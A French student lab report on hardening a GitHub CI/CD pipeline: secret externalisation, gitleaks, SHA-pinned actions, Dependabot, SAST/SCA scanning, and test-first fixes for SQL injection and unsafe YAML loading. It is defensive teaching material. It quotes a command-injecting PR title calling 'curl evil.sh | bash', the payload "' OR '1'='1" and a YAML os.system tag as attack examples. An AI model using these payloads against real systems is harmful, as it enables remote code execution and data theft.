6. O **PR #17** (`feat/externaliser-secrets`) : CI verte, fusionnée dans `main`. Le run CD qui suit (commit `ffa3543`) s'est déroulé ainsi :

   | Job | Résultat | Remarque |
   | --- | --- | --- |
   | `image` | OK (28 s) | image `sha-ffa3543` publiée |
   | `deploy-recette` | OK (11 s) | pas de secrets en recette : le conteneur démarre quand même, test de fumée OK |
   | `deploy-production` | OK (13 s) | lancé après l'**approbation de `atu0601`** (13:28) |
   | `release` | ignoré | normal : ce n'est pas un tag `v*` |

   - Recette, test de fumée OK avec le nouveau `deploy.sh` :
     ![tp3a-etape3-recette-smoke-ok](preuves/tp3a-etape3-recette-smoke-ok.png)
   - Production : dans les logs de l'étape « Déploiement », les 3 secrets sont bien transmis, et **GitHub les masque automatiquement** :
     ```
     SECRET_KEY: ***
     STORAGE_ACCESS_KEY_ID: ***
     STORAGE_SECRET_ACCESS_KEY: ***
     ```
     Puis le test de fumée passe : `{"status":"ok","version":"sha-ffa3543"}`, `Test de fumée OK (version sha-ffa3543)`.
     ![tp3a-etape3-production-deploiement](preuves/tp3a-etape3-production-deploiement.png)

**Bilan de l'étape 3 :** le code ne contient plus de secret (R1 pour le code actuel), les secrets sont rangés dans un coffre et lisibles seulement par le job de production approuvé (R7), et ils n'apparaissent jamais en clair dans les logs. Reste à traiter : les anciens secrets sont toujours dans l'**historique** Git, ce qui fait l'objet de l'étape 4.

**Étape 4 – gitleaks en CI et en pre-commit**

L'idée : bloquer les secrets **à deux endroits**. Sur le poste du développeur (pre-commit, avant même le commit) et dans le pipeline (CI, au cas où quelqu'un n'a pas installé le hook).

1. O **`.github/workflows/security.yml`**, job `secrets` (le job du sujet, avec quelques ajouts) :
   - déclenché sur chaque PR, sur `main` et à la main (`workflow_dispatch`) ;
   - `permissions: {}` pour le workflow, puis seulement `contents: read` + `pull-requests: read` pour le job (moindre privilège, R7) ;
   - `fetch-depth: 0` : récupère **tout l'historique**. Sans ça, le checkout ne prend que le dernier commit et gitleaks ne verrait pas les anciens secrets ;
   - `GITLEAKS_ENABLE_COMMENTS: false` : pas de commentaire automatique sur la PR, donc pas besoin de donner `pull-requests: write` au job.

2. **Le job échoue-t-il alors qu'on a retiré les secrets ?** **Oui** dès que gitleaks analyse tout l'historique. À l'étape 3, on a retiré les secrets du code **actuel**, mais les anciens commits (`d4426c0` pour `config.py`, `c451a5a` pour la clé SSH) contiennent toujours les valeurs. gitleaks lit les commits un par un : pour lui, le secret a fuité, même s'il n'est plus dans la dernière version. C'est exactement ce que dit R1 (« ni dans l'historique »).
   - Remarque : sur une PR ou un push, gitleaks-action n'analyse que les **nouveaux** commits, donc il ne retrouverait pas ces anciens secrets. C'est le lancement manuel (`workflow_dispatch`) qui analyse tout l'historique.
   - En local, `gitleaks git` trouvait bien les 2 fuites (étape 1).

   **Solution : `.gitleaksignore`.** On ne réécrit pas l'historique (décision de l'étape 2). On déclare donc les secrets **révoqués**, avec leur empreinte (champ `Fingerprint` de gitleaks = `commit:fichier:règle:ligne`) et la date de révocation :
   ```
   # Clé privée SSH commitée par erreur au Jour 1. Révoquée le 2026-12-02
   c451a5a9a04777acb07c6159e79f0d8a0d279b94:github:private-key:1

   # STORAGE_SECRET_ACCESS_KEY écrite en dur dans app/config.py. Révoquée le 2026-12-02
   d4426c06d5fd7f4169555977c07fe8a9a9d0d34e:app/config.py:generic-api-key:10
   ```
   - On ignore une **empreinte** précise (ce commit, ce fichier, cette ligne), pas une règle entière : si le même type de secret réapparaît ailleurs, il sera quand même détecté.
   - Ce fichier doit rester court et chaque ligne doit être justifiée : c'est la trace de la dérogation (R8).
   - J'ai aussi **supprimé du dépôt** les fichiers `github` et `github.pub` (la clé SSH du Jour 1) : ils étaient encore présents dans la dernière version.
   - Vérification en local : `gitleaks git` → **no leaks found**.

   **Ce qui s'est passé en vrai :** le 1er lancement manuel (`workflow_dispatch`) a **échoué**, mais pas pour les 2 fuites déjà ignorées (le log montre `skipping finding: fingerprint …` pour elles). Il a trouvé **2 fuites que gitleaks ne voyait pas en local**, toutes les deux de la règle `aws-access-token` :
   - `app/config.py` l. 9 (commit `d4426c0`) : l'identifiant `STORAGE_ACCESS_KEY_ID` ;
   - `RAPPORT.md` l. 323 (commit `c957b90`) : **le même identifiant, que j'avais recopié dans le rapport** à l'étape 2 (en expliquant comment filtrer les journaux). Une erreur classique : on documente un incident et on recopie la valeur fuitée dans la doc.

   ![tp3a-etape4-scan-historique-echec](preuves/tp3a-etape4-scan-historique-echec.png)

   **Pourquoi la CI trouve plus de choses qu'en local ?** Le log indique `gitleaks version: 8.24.3` : sans réglage, gitleaks-action utilise sa propre version, plus ancienne que la mienne (8.30.0). Dans la 8.24.3, la règle AWS accepte n'importe quel chiffre après `AKIA` ; dans la 8.30.0 elle n'accepte que le format réel des clés AWS (`A-Z` et `2-7`), donc notre identifiant (qui contient `0` et `1`) passe à travers. **Même outil, versions différentes, résultats différents.**

   Corrections (PR suivante) :
   - identifiant retiré de `RAPPORT.md` (remplacé par le nom de la variable) ;
   - les 2 empreintes `aws-access-token` ajoutées au `.gitleaksignore` (l'identifiant est révoqué avec la clé secrète) ;
   - `GITLEAKS_VERSION: 8.30.0` dans `security.yml` : **la même version partout** (poste, pre-commit, CI), pour que les résultats soient reproductibles ;
   - vérifié en local avec les **deux** versions (binaire 8.30.0 et image Docker `zricethezav/gitleaks:v8.24.3`) : **no leaks found**.

   Après la fusion (PR #20), nouveau lancement manuel de **Security** sur `main` : **vert**, « No leaks detected ». Le log confirme `gitleaks version: 8.30.0`, `event type: workflow_dispatch` (analyse de tout l'historique) et les fuites révoquées ignorées (`skipping finding: fingerprint …`).
   ![tp3a-etape4-scan-historique-ok](preuves/tp3a-etape4-scan-historique-ok.png)

3. O **`.pre-commit-config.yaml`** avec le hook officiel gitleaks (version `v8.30.0`, la même qu'en local), puis `pre-commit install` (ça crée `.git/hooks/pre-commit`).
   - Test : un fichier contenant un faux jeton `ghp_` suivi de 36 caractères, ajouté avec `git add`, puis `git commit` → **commit refusé** :
     ```
     Detect hardcoded secrets.................................................Failed
     - hook id: gitleaks
     RuleID:      github-pat
     WRN leaks found: 1
     ```
   - Le secret ne quitte jamais le poste : c'est la protection la plus tôt possible.
   - Limite : le hook est **local**. Un développeur qui ne fait pas `pre-commit install`, ou qui utilise `git commit --no-verify`, le contourne. C'est pour ça qu'on garde aussi le job en CI.
   - À l'inverse, un commit **sans** secret passe normalement : le hook affiche `Detect hardcoded secrets....Passed` et le commit est créé (ici, le commit de correction `0c3078d`). Le hook ne gêne donc pas le travail normal.
     ![tp3a-etape4-hook-passed](preuves/tp3a-etape4-hook-passed.png)

   - Capture du commit refusé : le hook affiche `Failed`, la règle `github-pat`, et le jeton est masqué (`REDACTED`). Le commit n'est pas créé.
     ![tp3a-etape4-hook-refus](preuves/tp3a-etape4-hook-refus.png)

4. O **Secret scanning et Push protection** (Settings › Advanced Security) : **déjà activés**. GitHub les active par défaut sur les dépôts publics. Vérifié avec l'API : `secret_scanning: enabled`, `secret_scanning_push_protection: enabled`.
   - Secret scanning : GitHub analyse le dépôt et alerte s'il reconnaît un vrai jeton (GitHub, AWS…).
   - Push protection : GitHub **refuse le push** s'il contient un jeton connu. C'est une 3e barrière, côté serveur, qu'on ne peut pas contourner avec `--no-verify`.

   ![tp3a-etape4-secret-protection](preuves/tp3a-etape4-secret-protection.png)

**Bilan : 3 barrières contre les secrets**

| Où | Outil | Quand | Contournable ? |
| --- | --- | --- | --- |
| Poste du développeur | pre-commit + gitleaks | avant le commit | oui (`--no-verify`, hook pas installé) |
| GitHub (serveur) | Push protection | au push | difficile (il faut justifier le contournement dans GitHub) |
| Pipeline | job `secrets` (gitleaks-action) | à chaque PR / push, et à la demande sur tout l'historique | non : la CI est obligatoire pour fusionner (si on l'ajoute aux checks requis) |

**Étape 5 – Durcir les workflows**

L'idée : un workflow est du code qui tourne avec des droits sur le dépôt (jeton `GITHUB_TOKEN`, secrets de production). S'il est compromis (action tierce piratée, injection), l'attaquant récupère ces droits. On réduit donc **ce qu'il peut faire** et **ce qu'on exécute sans le savoir**. Appliqué aux **4 workflows** : `ci.yml`, `cd.yml`, `rollback.yml`, `security.yml`.

1. O **`permissions: {}` au niveau du workflow, puis les droits job par job** (R7, moindre privilège). Par défaut, un job n'a donc **aucun** droit ; chacun déclare seulement ce qu'il utilise :

   | Workflow | Job | Droits |
   | --- | --- | --- |
   | `ci.yml` | `lint`, `test` | `contents: read` |
   | `cd.yml` | `image` | `contents: read`, `packages: write` (pousser l'image) |
   | `cd.yml` | `deploy-recette`, `deploy-production` | `contents: read`, `packages: read` |
   | `cd.yml` | `release` | `contents: write` (seul job qui écrit : créer la release) |
   | `rollback.yml` | `rollback` | `contents: read`, `packages: read` |
   | `security.yml` | `secrets` | `contents: read`, `pull-requests: read` |

   Avant, `ci.yml` donnait `contents: read` à tout le workflow, et `cd.yml` / `rollback.yml` n'avaient rien au niveau du workflow : un job ajouté plus tard sans `permissions:` aurait reçu les droits par défaut du dépôt.

2. O **`persist-credentials: false` sur tous les `actions/checkout`**. Par défaut, checkout **laisse le jeton GitHub dans `.git/config`** pour permettre des `git push`. N'importe quelle étape suivante (une dépendance pip, une action tierce) pourrait le lire. Aucun de nos jobs ne pousse avec `git` (la release utilise `gh` avec `GH_TOKEN`), donc on désactive partout.

3. O **Actions épinglées par SHA de commit complet**, version en commentaire. Un tag (`@v4`) est une étiquette **déplaçable** : si le dépôt de l'action est piraté, l'attaquant déplace `v4` vers du code malveillant et tous les pipelines l'exécutent au prochain run (c'est arrivé en mars 2025 avec `tj-actions/changed-files`, qui a affiché les secrets de milliers de dépôts dans les logs). Un SHA désigne **un contenu précis**, il ne peut pas être changé (même logique que le digest d'image du Jour 2).

   J'ai épinglé **toutes** les actions (pas seulement les 2 demandées), en gardant la même version majeure :

   | Action | Version | SHA |
   | --- | --- | --- |
   | `actions/checkout` | v4.4.0 | `11d5960a326750d5838078e36cf38b85af677262` |
   | `actions/setup-python` | v5.6.0 | `a26af69be951a213d495a4c3e4e4022e16d87065` |
   | `actions/upload-artifact` | v4.6.2 | `ea165f8d65b6e75b540449e92b4886f43607fa02` |
   | `docker/setup-buildx-action` | v3.12.0 | `8d2750c68a42422c14e847fe6c8ac0403b4cbd6f` |
   | `docker/login-action` | v3.7.0 | `c94ce9fb468520275223c153574b00df6fe4bcc9` |
   | `docker/metadata-action` | v5.10.0 | `c299e40c65443455700f0fdfc63efafe5b349051` |
   | `docker/build-push-action` | v6.19.2 | `10e90e3645eae34f1e60eeb005ba3a3d33f178e8` |
   | `gitleaks/gitleaks-action` | v2.3.9 | `ff98106e4c7b2bc287b24eaf42907196329070c7` |

   - Exemple : `uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0`
   - SHA trouvés avec `gh api repos/<action>/commits/<tag>`. Vérification : c'est le même SHA que GitHub affichait déjà pour `actions/checkout@v4` dans les logs du job gitleaks.
   - Contrepartie : un SHA ne se met pas à jour tout seul. C'est Dependabot (étape 6, écosystème `github-actions`) qui proposera les nouvelles versions par PR, avec le SHA et le commentaire mis à jour.

4. O **Aucune commande `run:` n'utilise `${{ github.event... }}`** (vérifié avec `grep`). Ces valeurs (titre de PR, nom de branche, message de commit) sont **écrites par l'utilisateur** : collées dans un script, une PR intitulée `"; curl evil.sh | bash; "` exécuterait la commande sur le runner.
   - Par précaution, j'ai aussi sorti des `run:` les `${{ needs.image.outputs.* }}` de `cd.yml` : ils passent maintenant par `env:` (`IMAGE`, `VERSION`) et le script lit `"$IMAGE"`. La valeur est alors traitée comme du **texte**, jamais comme du code shell. C'était déjà le cas dans `rollback.yml` (saisie `version`).

5. O **Vérifications** : YAML valide pour les 4 fichiers, et `actionlint` (outil d'analyse des workflows GitHub, lancé en Docker) ne trouve **aucune erreur**.

6. O **Résultat (PR #22)** : CI, Security et CD verts sur la PR puis sur `main`. Le run CD complet passe avec les nouveaux droits : `image` (29 s) → `deploy-recette` (19 s) → approbation de `atu0601` → `deploy-production` (13 s), `release` ignoré (pas de tag). Aucun job ne manque de droits.
   - Dans la capture, les étapes s'appellent maintenant `Run actions/checkout@11d5960…` et `Run docker/login-action@c94ce9f…` : GitHub exécute bien la version **épinglée par SHA**.
   - Dans les logs du job gitleaks, `persist-credentials: false` apparaît dans les paramètres du checkout, et la section « Removing auth » retire le jeton juste après la récupération du code.
   ![tp3a-etape5-cd-actions-epinglees](preuves/tp3a-etape5-cd-actions-epinglees.png)
   - Avertissement restant : « Node.js 20 is deprecated » pour `actions/checkout` v4 et `gitleaks-action` v2. Ces versions tournent sur Node 20, que GitHub abandonne. Il faudra passer aux versions majeures suivantes : c'est justement ce que Dependabot va proposer (étape 6).

**Étape 6 – Dependabot**

L'idée : nos dépendances (paquets Python, actions GitHub, image de base Docker) vieillissent et des failles y sont découvertes chaque semaine. Personne ne pense à vérifier à la main : Dependabot le fait pour nous et **ouvre une PR** pour chaque mise à jour. La PR passe par la CI (tests, gitleaks) et par la revue, comme n'importe quelle modification (R2). C'est ce qui permet de respecter R3 (pas de vulnérabilité haute/critique corrigeable en production) dans la durée.

1. O **`.github/dependabot.yml`** : 3 écosystèmes, vérification **hebdomadaire**, à la racine du dépôt (`directory: /`) :

   | Écosystème | Ce qu'il surveille | Préfixe des commits |
   | --- | --- | --- |
   | `pip` | `requirements.txt` et `requirements-dev.txt` | `chore(deps)` |
   | `github-actions` | les `uses:` des 4 workflows | `chore(ci)` |
   | `docker` | les `FROM python:3.12-slim` du `Dockerfile` | `chore(docker)` |

   - Les préfixes rendent les PR Dependabot faciles à repérer dans l'historique.
   - Pour `github-actions`, les actions sont épinglées par SHA (étape 5) : Dependabot met à jour **le SHA et le commentaire `# vX.Y.Z`** ensemble. Épinglage et mises à jour ne s'opposent donc pas.
   - Dependabot lit sa configuration sur la **branche par défaut** : il ne démarre qu'une fois le fichier fusionné dans `main`.

2. **À quoi s'attendre ?** Avant d'activer Dependabot, j'ai lancé `pip-audit -r requirements.txt` : **25 vulnérabilités connues dans 4 paquets**.

   | Paquet | Version actuelle | Vulnérabilités | Corrigé à partir de |
   | --- | --- | --- | --- |
   | `werkzeug` | 3.0.3 | 11 | 3.0.6 → 3.1.9 |
   | `jinja2` | 3.1.4 | 6 | 3.1.5 / 3.1.6 |
   | `requests` | 2.31.0 | 6 | 2.32.0 → 2.33.0 |
   | `flask` | 3.0.3 | 2 | 3.1.3 |

   Toutes ont un correctif disponible : au sens de R3, les composants livrés en production ne sont donc **pas conformes** aujourd'hui. Les PR Dependabot sont le moyen de corriger (traitement dans la partie B, consigne : ne pas les fusionner tout de suite).

3. O **Résultat** : quelques minutes après la fusion de la PR #24, Dependabot a ouvert **11 PR** (auteur `dependabot[bot]`, étiquette `dependencies`). Sur la capture, on voit les 11 PR avec le résultat de leur CI : 10 vertes (4/4), et la PR Flask en rouge.
   ![tp3a-etape6-pr-dependabot](preuves/tp3a-etape6-pr-dependabot.png)

   | PR | Écosystème | Mise à jour | Type | CI |
   | --- | --- | --- | --- | --- |
   | #31 | pip | `requests` 2.31.0 → 2.34.2 | mineure, **corrige des failles** | ✅ |
   | #32 | pip | `jinja2` 3.1.4 → 3.1.6 | correctif, **corrige des failles** | ✅ |
   | #33 | pip | `flask` 3.0.3 → 3.1.3 | mineure, **corrige des failles** | ❌ |
   | #34 | pip | `ruff` 0.7.4 → 0.17.6 | outil de dev | ✅ |
   | #35 | pip | `gunicorn` 22.0.0 → 27.0.1 | **majeure** | ✅ |
   | #25 | github-actions | `docker/build-push-action` 6.19.2 → 7.4.0 | **majeure** | ✅ |
   | #27 | github-actions | `docker/setup-buildx-action` 3.12.0 → 4.4.1 | **majeure** | ✅ |
   | #28 | github-actions | `actions/setup-python` 5.6.0 → 7.1.0 | **majeure** | ✅ |
   | #29 | github-actions | `gitleaks/gitleaks-action` 2.3.9 → 3.0.0 | **majeure** | ✅ |
   | #30 | github-actions | `docker/metadata-action` 5.10.0 → 6.2.0 | **majeure** | ✅ |
   | #26 | docker | `python` 3.12-slim → 3.15-slim | **majeure** (version de Python) | ✅ |

   Consigne respectée : **aucune n'est fusionnée** (traitement dans la partie B).

**Observations**

- **La PR Flask (#33) échoue en CI, et c'est normal.** Le log de `pip install` indique `ResolutionImpossible` : Flask 3.1.3 exige Werkzeug ≥ 3.1, mais `requirements.txt` fige `Werkzeug==3.0.3`. Dependabot met à jour **un paquet à la fois** et ne voit pas que les deux vont ensemble. La CI a fait son travail : elle bloque une mise à jour qui aurait cassé l'installation. Solution : mettre à jour Flask et Werkzeug dans la même PR, ou regrouper les mises à jour (`groups:` dans `dependabot.yml`).
- **Werkzeug, le paquet le plus vulnérable (11 failles), n'a pas de PR.** Par défaut, Dependabot ouvre **au maximum 5 PR par écosystème** (`open-pull-requests-limit: 5`). `pip` et `github-actions` en ont exactement 5 chacun : les autres mises à jour (Werkzeug, mais aussi `actions/checkout` qui provoque l'avertissement Node.js 20) attendent qu'une place se libère. Pistes : augmenter la limite, regrouper les mises à jour, ou activer **Dependabot security updates** (désactivé sur le dépôt), qui ouvre des PR dédiées aux failles en priorité.
- **CI verte ≠ mise à jour sans risque.** 9 PR sur 11 sont des versions **majeures**, qui peuvent changer le comportement. Exemple : la PR #26 passe Python de 3.12 à 3.15 **dans l'image Docker**, mais la CI teste le code avec Python 3.11 et 3.12 : son résultat vert ne dit rien du fonctionnement de l'image en 3.15. Il faut lire les notes de version et vérifier en recette avant de fusionner (R2 : revue humaine).


### TP 3B – Pipeline de sécurité

**Étape 7 – Compléter `security.yml`**

L'idée : la partie A a ajouté des contrôles **un par un** (gitleaks, Dependabot). Ici, on regroupe tous les contrôles de sécurité dans **un seul workflow**, qui tourne à chaque modification et produit des preuves (rapports, SBOM) pour l'audit.

**Déclencheurs**

| Déclencheur | Pourquoi |
| --- | --- |
| `push` sur `main` | contrôler ce qui est réellement fusionné |
| `pull_request` vers `main` | bloquer un problème **avant** la fusion (R4 : « à chaque modification ») |
| `schedule` `0 6 * * 1` (lundi 6 h UTC) | de nouvelles failles sont publiées tous les jours : un code qui ne change pas peut **devenir** vulnérable (R3). Sans ce scan hebdomadaire, on ne le verrait qu'au prochain commit |
| `workflow_dispatch` | lancement manuel (audit, vérification après correction) |

**Les 5 jobs, en parallèle** (aucun `needs:` entre eux : un job lent ne retarde pas les autres, et un échec n'empêche pas les autres rapports d'être produits)

| Job | Outil | Ce qu'il fait | Bloquant ? | PSSI |
| --- | --- | --- | --- | --- |
| `secrets` | gitleaks | secrets dans le code et l'historique (étape 4) | **Oui** | R1 |
| `sast` | Semgrep (conteneur `semgrep/semgrep`) | analyse du code avec les règles `p/python` et `p/owasp-top-ten`, rapport SARIF envoyé dans **Security › Code scanning** | Non (rapport) | R4 |
| `bandit` | Bandit | analyse du code Python, `--severity-level medium` : échoue sur Medium et High | **Oui** | R4 |
| `sca` | pip-audit + Trivy (`fs`) | failles connues des dépendances ; Trivy : `HIGH,CRITICAL`, `ignore-unfixed`, `exit-code: 1` | **Oui** | R3 |
| `image` | Trivy (`image`) + SBOM | build de l'image, scan (mêmes seuils), SBOM CycloneDX archivé **90 jours** | **Oui** | R5, R6, R10 |

**Pourquoi Semgrep n'est pas bloquant mais Bandit l'est ?** Semgrep applique des centaines de règles génériques (dont OWASP) et produit plus de faux positifs : le rendre bloquant obligerait à trier beaucoup d'alertes avant de pouvoir fusionner. Il sert de **rapport** consulté dans Code scanning (historique des alertes, état ouvert / corrigé / ignoré). Bandit, spécialisé Python et filtré à partir de Medium, applique directement R4 (« anomalies de sévérité moyenne ou supérieure bloquantes »).

**Choix de configuration**
- **Même durcissement qu'à l'étape 5** : `permissions: {}` au niveau du workflow, droits job par job. Seul `sast` reçoit `security-events: write` (envoyer le SARIF) ; tous les autres sont en `contents: read`. `persist-credentials: false` sur chaque checkout.
- **Tout est épinglé** : les actions par SHA (`github/codeql-action/upload-sarif` v3.39.5, `aquasecurity/trivy-action` v0.36.0…), le conteneur Semgrep par **digest** (`semgrep/semgrep:1.187.0@sha256:0c8dfa…`), Bandit (`1.9.4`) et pip-audit (`2.10.1`) par version. Un outil de sécurité qui change tout seul de version peut changer ses résultats (vu à l'étape 4 avec gitleaks 8.24 / 8.30).
- **`if: always()`** sur l'envoi du SARIF, sur Trivy après pip-audit, et sur le SBOM : même si une étape échoue, les autres rapports sont produits. Le SBOM est justement utile quand le scan de l'image a trouvé un problème.
- **SBOM** : inventaire de tous les composants de l'image (paquets Debian + paquets Python, avec leurs versions), au format standard **CycloneDX**, archivé comme artefact avec `retention-days: 90` (R10). Si une nouvelle faille est publiée, on peut savoir en quelques secondes quelles versions livrées sont concernées, sans reconstruire l'image (R6).
- Vérifié avec `actionlint` : **aucune erreur**.

**Ce qu'on attend sur le code actuel** (tests faits en local avant de pousser) :
- `bandit` : **échec** (3 alertes Medium : B104, B608, B506, vues à l'étape 1) ;
- `sca` : **échec**, mais à cause de **pip-audit** (25 failles). Trivy `fs` trouve 13 failles dans `requirements.txt`, mais elles sont toutes **LOW ou MEDIUM** : sous le seuil `HIGH,CRITICAL`, il ne bloque pas. Les deux outils n'utilisent ni les mêmes bases de failles ni le même seuil (pip-audit n'a pas de filtre de sévérité) ;
- `sast` : vert, avec 6 alertes envoyées dans Code scanning ;
- `image` : résultat inconnu avant le run (scan local de l'image non réalisé) → **échec**, voir étape 8.

**Étape 8 – Rendre les contrôles obligatoires**

1. O **Checks obligatoires sur `main`** (Settings › Rulesets › `TheRules` › Require status checks to pass) : `Secrets (gitleaks)`, `Bandit`, `SCA (pip-audit + Trivy)`, `Image (Trivy + SBOM)`. `SAST (Semgrep)` n'est volontairement pas obligatoire (rapport).
   - **Découverte en le faisant : la liste était vide.** La règle « Require status checks to pass » était cochée depuis le Jour 1, mais **sans aucun check dedans** : la CI (`lint`, `test`) n'a donc jamais été réellement obligatoire. Une PR avec des tests en échec aurait pu être fusionnée.
   - Avant / après :
     ![tp3b-etape8-checks-avant](preuves/tp3b-etape8-checks-avant.png)
     ![tp3b-etape8-checks-requis](preuves/tp3b-etape8-checks-requis.png)

2. O **Lancement sur le code actuel : le workflow échoue**, comme attendu. Sur la PR #37 puis sur `main` après fusion (run du push `Merge pull request #37`) :

   | Job | Résultat |
   | --- | --- |
   | `Secrets (gitleaks)` | ✅ |
   | `SAST (Semgrep)` | ✅ (non bloquant, 6 alertes envoyées dans Code scanning) |
   | `Bandit` | ❌ |
   | `SCA (pip-audit + Trivy)` | ❌ |
   | `Image (Trivy + SBOM)` | ❌ (le SBOM est quand même produit et archivé grâce à `if: always()`) |

   ![tp3b-etape8-pr-checks](preuves/tp3b-etape8-pr-checks.png)

3. **Liste des problèmes détectés**

   **Code de l'application (SAST)**

   | Outil | Règle | Fichier:ligne | Sévérité | Problème |
   | --- | --- | --- | --- | --- |
   | Bandit | B104 `hardcoded_bind_all_interfaces` (CWE-605) | `wsgi.py:6` | Medium | `app.run(host="0.0.0.0", debug=True)` : écoute sur toutes les interfaces, mode debug |
   | Bandit | B608 `hardcoded_sql_expressions` (CWE-89) | `app/routes.py:70` | Medium | requête SQL construite par concaténation avec `q` : injection SQL |
   | Bandit | B506 `yaml_load` (CWE-20) | `app/routes.py:78` | Medium | `yaml.load(..., Loader=yaml.Loader)` sur des données de l'utilisateur |
   | Semgrep | `tainted-sql-string` | `app/routes.py:70` | Error | même injection SQL que B608 |
   | Semgrep | `avoid-pyyaml-load` | `app/routes.py:78` | Error | même problème que B506 |
   | Semgrep | `avoid_app_run_with_bad_host` | `wsgi.py:6` | Warning | même problème que B104 |
   | Semgrep | `dependabot-missing-cooldown` | `.github/dependabot.yml:7`, `:16`, `:24` | Warning | pas de délai avant d'adopter une version qui vient de sortir |

   ![tp3b-etape8-bandit-1](preuves/tp3b-etape8-bandit-1.png)
   ![tp3b-etape8-bandit-2](preuves/tp3b-etape8-bandit-2.png)

   **Dépendances Python (SCA, `pip-audit`)** – 25 lignes dans le rapport, soit **14 failles distinctes** (11 identifiants apparaissent deux fois) dans 4 paquets :

   | Paquet | Version | Identifiants | Corrigé en |
   | --- | --- | --- | --- |
   | `werkzeug` | 3.0.3 | PYSEC-2026-1860, -2044, -2045, -2046, -2320, -3417, -4312 | 3.0.6 à 3.1.9 (→ **3.1.9** couvre tout) |
   | `jinja2` | 3.1.4 | PYSEC-2026-1471, -1472, -1475 | **3.1.6** |
   | `requests` | 2.31.0 | PYSEC-2026-1872, -1873, -2275 | **2.33.0** |
   | `flask` | 3.0.3 | PYSEC-2026-2151 | **3.1.3** |

   Trivy (`fs`) sur les mêmes dépendances : **aucune faille HIGH ou CRITICAL** (ses 13 failles sont LOW / MEDIUM). Le job `sca` échoue donc uniquement à cause de pip-audit.

   **Image Docker (Trivy `image`)**

   | Outil | CVE | Composant | Sévérité | Version installée → corrigée |
   | --- | --- | --- | --- | --- |
   | Trivy | CVE-2026-124851 | `libzstd1` (paquet Debian 13.8 de l'image de base) | HIGH | `1.5.7+dfsg-1` → `1.5.7+dfsg-1+deb13u1` |

   ![tp3b-etape8-trivy-image](preuves/tp3b-etape8-trivy-image.png)

   **Security › Code scanning** : les 6 alertes Semgrep y apparaissent (outil « Semgrep OSS »), avec leur état (ouverte / corrigée / ignorée). Elles restent visibles d'un run à l'autre, contrairement aux logs.

   ![tp3b-etape8-code-scanning](preuves/tp3b-etape8-code-scanning.png)

**Observations**

- **Bandit et Semgrep trouvent les 3 mêmes failles de code**, avec des niveaux différents (Medium pour Bandit, Error pour Semgrep sur l'injection SQL et `yaml.load`). Semgrep trouve en plus un problème de **configuration** (`dependabot.yml`), car ses règles ne se limitent pas au Python.
- **pip-audit et Trivy ne sont pas d'accord** sur les mêmes dépendances : pip-audit bloque sur toute faille connue, Trivy filtre à partir de HIGH. Sans pip-audit, le job `sca` serait vert alors que 14 failles corrigeables existent. C'est l'intérêt d'avoir deux outils.
- **La faille de l'image ne vient pas de notre code** : elle est dans un paquet système de `python:3.12-slim`. Reconstruire l'image avec une base à jour suffit (c'est aussi pour ça qu'on scanne l'image et pas seulement le code, R5).
- **Effet de bord voulu** : maintenant que ces checks sont obligatoires, **plus aucune PR ne peut être fusionnée** tant que le code n'est pas corrigé, y compris les PR Dependabot (leur run Security échoue aussi). Les problèmes listés ici sont à corriger dans la partie C.
- Réglage à améliorer : 2 checks sont acceptés de « Any source ». Il vaut mieux choisir « GitHub Actions » pour tous : sinon, n'importe quelle application ayant accès au dépôt pourrait publier un statut vert portant le même nom.

### TP 3C – Remédiation, non-régression et conformité

Tout est fait sur la branche `fix/securite`.

**Étape 9 – Corriger le code (test d'abord)**

Méthode : pour chaque faille, j'écris d'abord un test qui **reproduit l'attaque** dans `tests/test_security.py`, je vérifie qu'il **échoue** sur l'ancien code (la faille est bien là), puis je corrige et je vérifie qu'il **passe**. Ce test reste ensuite dans la CI : si quelqu'un réintroduit la faille, il redevient rouge (non-régression).

1. **Les tests sur l'ancien code : 6 échecs** (`pytest tests/test_security.py`) :
   ```
   test_recherche_injection_sql_ne_renvoie_rien       assert [{... 'Tâche secrète'}] == []
   test_recherche_caracteres_speciaux_sans_erreur     sqlite3.OperationalError: near "API": syntax error
   test_import_yaml_refuse_objet_python               assert 201 == 400
   test_import_yaml_refuse_autre_chose_qu_une_liste   assert 201 == 400
   test_serveur_dev_sans_debug                        assert not (True and True is True)
   test_serveur_dev_pas_sur_toutes_les_interfaces     assert not (True and '0.0.0.0' == '0.0.0.0')
   6 failed, 1 passed
   ```
   Chaque message montre la faille : la recherche `' OR '1'='1` renvoie **toutes** les tâches, une simple apostrophe fait **planter** la requête SQL, et le document YAML `!!python/object/apply:os.system` est **accepté** (201), donc la commande a été exécutée sur le serveur. Le test qui passe déjà (`test_import_yaml_liste_simple_fonctionne`) vérifie que la correction ne casse pas l'import normal.

2. **Les corrections**

   | Faille | Fichier | Avant | Après |
   | --- | --- | --- | --- |
   | Injection SQL (B608, CWE-89) | `app/routes.py` | `"... LIKE '%" + q + "%'"` | requête **paramétrée** : `"... LIKE ?", (f"%{q}%",)`. La valeur est envoyée à part, SQLite la traite comme du texte |
   | Désérialisation YAML (B506, CWE-20) | `app/routes.py` | `yaml.load(..., Loader=yaml.Loader)` | `yaml.safe_load(...)` (refuse les balises `!!python/...`), erreur YAML → **400**, et le document doit être une **liste** sinon **400** |
   | Serveur de dev exposé (B104, CWE-605) | `wsgi.py` | `app.run(host="0.0.0.0", debug=True)` | `app.run(host="127.0.0.1", port=8000)`, sans debug. Le mode debug de Werkzeug permet d'exécuter du Python depuis le navigateur |
   | Délai Dependabot (Semgrep `dependabot-missing-cooldown`) | `.github/dependabot.yml` | aucun délai | `cooldown: default-days: 7` : une version piégée publiée sur PyPI est en général détectée et retirée avant qu'on l'adopte |

   Pour le serveur : en production, l'image lance **gunicorn** (`-b 0.0.0.0:8000` dans le Dockerfile). Là, écouter sur toutes les interfaces est normal et nécessaire (le conteneur doit être joignable), et gunicorn n'a pas de mode debug. Le `app.run` de `wsgi.py` ne sert qu'au poste du développeur. Le test vérifie le fichier avec le module `ast` (lecture du code Python sans l'exécuter).

3. **Après correction : tout passe**

   | Vérification | Avant | Après |
   | --- | --- | --- |
   | `pytest` (tous les tests) | 6 échecs | **16 passent** (9 anciens + 7 nouveaux) |
   | `bandit -r app wsgi.py --severity-level medium` | 3 Medium | **0** |
   | Semgrep (`p/python` + `p/owasp-top-ten`) | 6 alertes | **0** |
   | `ruff check .` | OK | OK |

   Vérifié aussi **dans le conteneur** (image reconstruite) : `/health` répond, l'import YAML piégé renvoie **400**, la recherche `' OR '1'='1` renvoie `[]`.

**Étape 10 – Mettre à jour les dépendances**

| Paquet | Avant | Après | Source |
| --- | --- | --- | --- |
